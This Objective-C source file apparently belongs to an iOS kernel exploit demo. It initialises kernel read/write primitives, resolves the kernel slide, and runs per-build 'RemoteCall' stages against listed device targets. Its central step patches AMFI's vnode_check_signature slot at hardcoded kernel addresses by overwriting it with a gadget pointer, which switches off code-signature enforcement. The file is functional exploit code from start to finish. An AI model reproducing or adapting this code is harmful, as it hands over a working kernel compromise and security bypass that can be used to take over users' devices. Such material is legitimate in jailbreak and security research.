#import "bridging_header.h"
#import "bulk_session_lease.h"
#import "demo_target.h"
#import "remotecall/duo_milestone.h"
#import "remotecall/duo_worker_io.h"
#import "krw.h"
#import "rc_compat.h"
#import "remotecall.h"

static void DemoLog(NSString *line)
{
    NSLog(@"[Demo] %@", line);
    static NSFileHandle *handle;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSString *path = [NSHomeDirectory()
            stringByAppendingPathComponent:@"Documents/Demo.log"];
        [NSFileManager.defaultManager createFileAtPath:path
                                              contents:nil
                                            attributes:nil];
        handle = [NSFileHandle fileHandleForWritingAtPath:path];
        [handle seekToEndOfFile];
    });

    NSData *data = [[line stringByAppendingString:@"\n"]
        dataUsingEncoding:NSUTF8StringEncoding];
    @try {
        [handle writeData:data];
    } @catch (__unused NSException *exception) {
    }
}

static void ReportRemoteCallStage(void (^report)(DemoPhase), NSInteger stage)
{
    switch (stage) {
        case 0: report(DemoPhaseFind); break;
        case 1: report(DemoPhaseRemoteCall); break;
        case 2: report(DemoPhaseRemoteCall2); break;
        case 3: report(DemoPhaseRemoteCall3); break;
        default: break;
    }
}

static BOOL RunDuo(void (^report)(DemoPhase))
{
    RCDuoWorkerIOPrepareLocalToken();
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCDuoWorkerIOServer();
    });

    RCDuoWorkerIO io = {.fd = -1};
    NSError *error = nil;
    BOOL connected = RCDuoWorkerIOConnect(&io, NULL, &error);
    BOOL attached = connected && krw_duo_attach_worker_io(&io, &error);
    BOOL passed = attached && krw_duo_remote_call(^(NSInteger stage) {
        ReportRemoteCallStage(report, stage);
    }, ^(NSString *line) {
        DemoLog(line);
    }, &error);

    if (attached) krw_duo_detach_worker_io();
    if (io.fd >= 0 && !krw_duo_worker_io_quarantined()) {
        RCDuoWorkerIOQuiesce(&io, NULL);
        RCDuoWorkerIOClose(&io);
    }
    if (!passed) {
        DemoLog([NSString stringWithFormat:@"Duo RemoteCall failed: %@",
            error.localizedDescription ?: @"unknown error"]);
    }
    return passed;
}

static BOOL RunLegacy(KRWInfo info, void (^report)(DemoPhase))
{
    rc_compat_init(info.kernelSlide);

    NSString *error = nil;
    if (!RCBulkSessionBegin(&error)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session begin failed; reboot before retrying: %@", error]);
        return NO;
    }

    int status = rc_run(^(NSInteger stage) {
        ReportRemoteCallStage(report, stage);
    });

    NSString *endError = nil;
    if (!RCBulkSessionEnd(&endError)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session end failed; reboot before retrying: %@", endError]);
        return NO;
    }
    if (status != 0) {
        DemoLog([NSString stringWithFormat:@"RemoteCall failed: %d", status]);
        return NO;
    }
    return YES;
}

static NSString *gDemoLastFailure;

NSString *DemoLastFailure(void)
{
    return gDemoLastFailure;
}

static void DemoFail(void (^report)(DemoPhase), NSString *reason)
{
    gDemoLastFailure = reason.length ? reason : @"unknown error";
    DemoLog(gDemoLastFailure);
    report(DemoPhaseFailed);
}

void RemoteCallRun(void (^phase)(DemoPhase))
{
    void (^report)(DemoPhase) = [phase copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSString *machine = nil;
        NSString *build = nil;
        RCDemoTarget target = RCDemoCurrentTarget(&machine, &build);
        if (target == RCDemoTargetUnsupported) {
            DemoFail(report, [NSString stringWithFormat:
                @"unsupported target %@/%@", machine, build]);
            return;
        }

        if (target == RCDemoTargetLegacy24B156) {
            NSString *error = nil;
            if (!RCBulkSessionAdmit(&error)) {
                DemoFail(report, error);
                return;
            }
        }

        report(DemoPhaseKASLR);
        int status = krw_init(^(NSString *line) {
            DemoLog(line);
            if ([line containsString:@"KASLR RESOLVED"] ||
                [line containsString:@"KASLR CACHE HIT"]) {
                report(DemoPhaseExploit);
            }
        });
        if (status != KRWStatusOK) {
            DemoFail(report, [NSString stringWithFormat:
                @"krw_init failed: %@\nFirst run needs Wi-Fi to download "
                @"the exact-build kernelcache; reboot and retry on Wi-Fi.",
                krw_last_error()]);
            return;
        }

        KRWInfo info = krw_info();
        DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx",
            info.kernelSlide, info.kernelBase]);

        // ---- AMFI vnode_check_signature patch (auth-rebase low-32 replacement) ----
        uint64_t amfiSlot   = 0xfffffe0008129300ULL + info.kernelSlide;
        uint64_t amfiGadget = 0xfffffe000849bc78ULL + info.kernelSlide;
        uint64_t amfiOrig   = 0;
        int amfiRead = krw_kreadbuf(amfiSlot, &amfiOrig, sizeof(amfiOrig));
        DemoLog([NSString stringWithFormat:@"AMFI slot=%#llx gadget=%#llx read=%d orig=%#llx",
                 amfiSlot, amfiGadget, amfiRead, amfiOrig]);
        if (amfiRead == KRWStatusOK) {
            uint64_t amfiNew = (amfiOrig & 0xffffffff00000000ULL) | (amfiGadget & 0xffffffffULL);
            int amfiWrite = krw_kwritebuf(amfiSlot, &amfiNew, sizeof(amfiNew));
            uint64_t amfiCheck = 0;
            krw_kreadbuf(amfiSlot, &amfiCheck, sizeof(amfiCheck));
            DemoLog([NSString stringWithFormat:@"AMFI write=%d new=%#llx check=%#llx ok=%d",
                     amfiWrite, amfiNew, amfiCheck, amfiCheck == amfiNew]);
        }

        BOOL x1RemoteCall = target == RCDemoTargetDuo24A94425 ||
            target == RCDemoTargetX1Phone24A446;
        BOOL passed = x1RemoteCall ? RunDuo(report) :
            RunLegacy(info, report);
        if (passed) {
            report(DemoPhaseDone);
        } else {
            DemoFail(report, @"RemoteCall failed; see Demo.log in "
                @"Files > On My iPhone > Demo");
        }
    });
}
